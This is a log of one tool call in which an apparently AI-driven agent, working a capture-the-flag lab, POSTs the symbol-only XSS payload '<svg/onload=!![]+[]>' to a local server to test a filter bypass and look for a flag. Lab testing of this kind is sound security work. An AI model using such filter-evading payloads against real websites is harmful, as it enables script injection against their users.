# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 验证纯符号XSS payload是否绕过过滤并触发执行或返回flag","directly_call_tool_name":"do_http_request","directly_call_tool_params":"{\"url\": \"http://127.0.0.1:32786/page\", \"method\": \"POST\", \"post-params\": \"name=\u003csvg/onload=!![]+[]\u003e\", \"keyword\": \"Sorry\", \"regexp-match\": \"(?i)(flag|onload)\", \"show-request\": \"yes\", \"timeout\": 10, \"redirect-times\": 3, \"https\": \"auto\"}","identifier":"pure_symbol_xss_exec_test","next_movements":[{"id":"pure_symbol_xss_exec","op":"doing"}]}
```

